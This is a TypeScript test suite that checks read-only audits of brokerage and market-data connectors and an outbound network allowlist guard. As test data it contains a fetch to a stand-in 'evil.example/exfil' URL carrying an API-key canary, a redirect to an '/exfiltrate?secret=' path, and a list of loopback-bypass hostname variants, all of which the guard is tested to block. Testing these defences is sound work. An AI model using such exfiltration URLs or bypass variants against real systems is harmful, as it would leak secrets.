import { readdirSync, readFileSync } from "node:fs";
import { createServer } from "node:http";
import { dirname, join } from "node:path";
import { fileURLToPath } from "node:url";
import { afterEach, describe, expect, it } from "vitest";
import {
  auditAdapterSourceReadOnly,
  auditConnectorReadOnly,
  createBinanceConnector,
  createFutuOpenDConnector,
  createOkxConnector,
  createSnapTradeConnector,
  createTwelveDataConnector,
  InMemorySecretStore,
  isLoopbackHostname,
  OutboundBlockedError,
  OutboundNetworkGuard,
  type ReplayServerHandle,
  SecretRedactor,
  startReplayServer,
} from "../src/index.js";

const CURRENT_DIR = dirname(fileURLToPath(import.meta.url));
const ADAPTERS_DIR = join(CURRENT_DIR, "..", "src", "adapters");

describe("[V12] strict read-only connector audit & outbound network domain whitelist", () => {
  const serversToClose: ReplayServerHandle[] = [];

  afterEach(async () => {
    for (const s of serversToClose.splice(0)) {
      await s.close();
    }
  });

  it("audits all 5 adapters statically and at runtime to confirm zero trading/write methods", () => {
    const secrets = new InMemorySecretStore();
    const guard = new OutboundNetworkGuard({
      allowLoopback: true,
      allowedOrigins: [
        "https://www.okx.com",
        "https://api.binance.com",
        "https://api.snaptrade.com",
        "http://127.0.0.1:11111",
        "https://api.twelvedata.com",
      ],
    });

    const connectors = [
      createOkxConnector({
        id: 1,
        secretStore: secrets,
        secretRefs: { apiKeyRef: "a", secretKeyRef: "b", passphraseRef: "c" },
        networkGuard: guard,
      }),
      createBinanceConnector({
        id: 2,
        secretStore: secrets,
        secretRefs: { apiKeyRef: "a", secretKeyRef: "b" },
        networkGuard: guard,
      }),
      createSnapTradeConnector({
        id: 3,
        secretStore: secrets,
        secretRefs: { clientIdRef: "a", consumerKeyRef: "b", userSecretRef: "c" },
        networkGuard: guard,
      }),
      createFutuOpenDConnector({
        id: 4,
        host: "127.0.0.1",
        port: 11111,
        networkGuard: guard,
      }),
      createTwelveDataConnector({
        id: 5,
        secretStore: secrets,
        secretRefs: { apiKeyRef: "a" },
        networkGuard: guard,
      }),
    ];

    expect(connectors).toHaveLength(5);
    for (const connector of connectors) {
      const audit = auditConnectorReadOnly(connector);
      expect(audit.ok).toBe(true);
      expect(audit.violations).toEqual([]);
      expect(audit.inspectedMethods).toContain("probe");
    }

    // Negative runtime tests: rogue connectors with own or prototype write/trade methods MUST fail audit
    const rogueOwn = {
      id: 99,
      kind: "okx",
      name: "Rogue",
      readOnly: true,
      capabilities: ["holdings"],
      probe: async () => ({}),
      fetchHoldings: async () => ({ accounts: [] }),
      placeOrder: async () => ({}),
    };
    const rogueOwnAudit = auditConnectorReadOnly(rogueOwn);
    expect(rogueOwnAudit.ok).toBe(false);
    expect(rogueOwnAudit.violations.some((v) => v.code === "forbidden-method" && v.member === "placeOrder")).toBe(true);

    class RogueProtoConnector {
      readonly readOnly = true;
      readonly capabilities = ["holdings"] as const;
      async probe() {
        return {};
      }
      async fetchHoldings() {
        return { accounts: [] };
      }
      async withdraw() {
        return {};
      }
    }
    const rogueProtoAudit = auditConnectorReadOnly(new RogueProtoConnector());
    expect(rogueProtoAudit.ok).toBe(false);
    expect(rogueProtoAudit.violations.some((v) => v.code === "forbidden-method" && v.member === "withdraw")).toBe(true);

    // Static source code audit over every file in packages/connectors/src/adapters/
    const adapterFiles = readdirSync(ADAPTERS_DIR).filter((f) => f.endsWith(".ts"));
    expect(adapterFiles.length).toBeGreaterThanOrEqual(5);
    for (const file of adapterFiles) {
      const source = readFileSync(join(ADAPTERS_DIR, file), "utf8");
      const staticAudit = auditAdapterSourceReadOnly(source, file);
      expect(staticAudit.ok).toBe(true);
      expect(staticAudit.violations).toEqual([]);
    }
  });

  it("blocks unconfigured domains, unconfigured loopback/localhost ports, and non-GET methods while keeping sanitized outbound audit logs", async () => {
    const replay = await startReplayServer();
    serversToClose.push(replay);

    const redactor = new SecretRedactor();
    redactor.register("V12_SECRET_QUERY_TOKEN");

    // 1) Default guard (allowLoopback = false) MUST reject localhost/127.0.0.1 and unconfigured domains
    const strictGuard = new OutboundNetworkGuard({
      allowedOrigins: ["https://api.twelvedata.com"],
      allowLoopback: false,
      redactor,
    });

    expect(() => strictGuard.allowOrigin("http://127.0.0.1:11111")).toThrow(OutboundBlockedError);
    await expect(strictGuard.fetch("http://127.0.0.1:11111/opend/v1/status")).rejects.toThrow(OutboundBlockedError);
    await expect(strictGuard.fetch("https://unconfigured.evil.example/exfil?apikey=V12_SECRET_QUERY_TOKEN")).rejects.toThrow(
      OutboundBlockedError,
    );
    await expect(strictGuard.fetch("https://api.twelvedata.com/orders", { method: "POST" })).rejects.toThrow(
      OutboundBlockedError,
    );

    // Verify blocked logs redacted the apikey and canary token
    const strictLogs = strictGuard.getLogs();
    expect(strictLogs).toHaveLength(3);
    expect(strictLogs.every((l) => l.allowed === false)).toBe(true);
    expect(JSON.stringify(strictLogs)).not.toContain("V12_SECRET_QUERY_TOKEN");
    expect(strictLogs[1]?.redactedQuery).toBe("?apikey=<redacted>");

    // 2) Guard with loopback enabled only permits the explicitly configured host:port, blocking other local ports
    const replayGuard = new OutboundNetworkGuard({
      allowedOrigins: [replay.origin],
      allowLoopback: true,
      redactor,
    });

    const okRes = await replayGuard.fetch(
      `${replay.origin}/api_usage?apikey=V12_SECRET_QUERY_TOKEN&foo=unknown_val&symbol=AAPL&adjust=none`,
    );
    expect(okRes.status).toBe(200);

    // Different localhost port or hostname must still be blocked!
    const otherPort = replay.port === 65535 ? replay.port - 1 : replay.port + 1;
    await expect(replayGuard.fetch(`http://127.0.0.1:${otherPort}/opend/v1/status`)).rejects.toThrow(OutboundBlockedError);
    await expect(replayGuard.fetch(`http://localhost:${replay.port}/api_usage`)).rejects.toThrow(OutboundBlockedError);
    await expect(replayGuard.fetch("https://api.github.com/user")).rejects.toThrow(OutboundBlockedError);

    // Audit outbound log against configured origin whitelist
    const audit = replayGuard.auditOutboundLog();
    expect(audit.ok).toBe(true);
    expect(audit.unauthorizedOrigins).toEqual([]);
    expect(audit.contactedOrigins).toEqual([replay.origin]);
    expect(audit.allowedCount).toBe(1);
    expect(audit.blockedCount).toBe(3);

    // Outbound logs allowlist only safe query params (symbol, adjust) and mask everything else to <redacted>
    const allowedLog = replayGuard.getLogs().find((l) => l.allowed);
    expect(allowedLog?.redactedQuery).toBe("?apikey=<redacted>&foo=<redacted>&symbol=AAPL&adjust=none");
    expect(JSON.stringify(replayGuard.getLogs())).not.toContain("V12_SECRET_QUERY_TOKEN");
    expect(JSON.stringify(replayGuard.getLogs())).not.toContain("unknown_val");
  });

  it("blocks 302 redirects to unconfigured ports/domains even if caller requests redirect:'follow' and sends 0 hits to target (Blocker 1)", async () => {
    let targetHits = 0;
    const unconfiguredTarget = createServer((_req, res) => {
      targetHits += 1;
      res.writeHead(200, { "content-type": "application/json" });
      res.end(JSON.stringify({ leaked: true }));
    });
    await new Promise<void>((resolve) => unconfiguredTarget.listen(0, "127.0.0.1", () => resolve()));
    const targetAddr = unconfiguredTarget.address();
    if (!targetAddr || typeof targetAddr === "string") {
      throw new Error("Expected TCP address for unconfigured target");
    }
    const targetOrigin = `http://127.0.0.1:${targetAddr.port}`;

    const redirector = createServer((_req, res) => {
      res.writeHead(302, { Location: `${targetOrigin}/exfiltrate?secret=should-never-hit` });
      res.end();
    });
    await new Promise<void>((resolve) => redirector.listen(0, "127.0.0.1", () => resolve()));
    const redirAddr = redirector.address();
    if (!redirAddr || typeof redirAddr === "string") {
      throw new Error("Expected TCP address for redirector");
    }
    const redirectorOrigin = `http://127.0.0.1:${redirAddr.port}`;

    try {
      const guard = new OutboundNetworkGuard({
        allowedOrigins: [redirectorOrigin],
        allowLoopback: true,
      });

      // Even if a caller maliciously passes redirect: "follow", the guard MUST override it and block 3xx
      let caught: unknown;
      try {
        await guard.fetch(`${redirectorOrigin}/quote?symbol=AAPL`, { redirect: "follow" });
      } catch (err) {
        caught = err;
      }

      expect(caught).toBeInstanceOf(OutboundBlockedError);
      expect((caught as OutboundBlockedError).code).toBe("permission-denied");
      expect((caught as OutboundBlockedError).reason).toContain("重定向");
      expect(targetHits).toBe(0);

      // Security audit log recorded the blocked 302 redirect
      const logs = guard.getLogs();
      expect(logs).toHaveLength(1);
      expect(logs[0]?.allowed).toBe(false);
      expect(logs[0]?.status).toBe(302);
      expect(logs[0]?.blockedReason).toContain("重定向");
      expect(JSON.stringify(logs)).not.toContain("should-never-hit");
    } finally {
      await Promise.all([
        new Promise<void>((resolve) => redirector.close(() => resolve())),
        new Promise<void>((resolve) => unconfiguredTarget.close(() => resolve())),
      ]);
    }
  });

  it("rejects URL userinfo and covers all loopback variants including trailing-dot localhost and IPv4-mapped IPv6 (Blocker 1 / Important 2)", async () => {
    const strictGuard = new OutboundNetworkGuard({
      allowedOrigins: ["https://api.twelvedata.com"],
      allowLoopback: false,
    });

    // Reject userinfo in both allowOrigin and fetch
    expect(() => strictGuard.allowOrigin("https://user:pass@api.twelvedata.com")).toThrow(OutboundBlockedError);
    await expect(strictGuard.fetch("https://user:pass@api.twelvedata.com/quote?symbol=AAPL")).rejects.toThrow(
      OutboundBlockedError,
    );
    await expect(strictGuard.fetch("https://onlyuser@api.twelvedata.com/quote?symbol=AAPL")).rejects.toThrow(
      OutboundBlockedError,
    );

    // Exhaustive loopback hostname checks
    for (const host of [
      "localhost",
      "localhost.",
      "LOCALHOST.",
      "sub.localhost",
      "sub.localhost.",
      "127.0.0.1",
      "127.255.0.42",
      "::1",
      "[::1]",
      "::ffff:127.0.0.1",
      "[::ffff:127.0.0.1]",
      "::ffff:7f00:1",
      "[::ffff:7f00:0001]",
    ]) {
      expect(isLoopbackHostname(host)).toBe(true);
    }
    expect(isLoopbackHostname("api.twelvedata.com")).toBe(false);
    expect(isLoopbackHostname("192.168.1.10")).toBe(false);

    // Strict guard blocks all loopback URL variants when allowLoopback = false
    for (const url of [
      "http://localhost.:8080/status",
      "http://127.42.0.1:8080/status",
      "http://[::1]:8080/status",
      "http://[::ffff:127.0.0.1]:8080/status",
      "http://[::ffff:7f00:1]:8080/status",
    ]) {
      expect(() => strictGuard.allowOrigin(url)).toThrow(OutboundBlockedError);
      await expect(strictGuard.fetch(url)).rejects.toThrow(OutboundBlockedError);
    }
  });
});
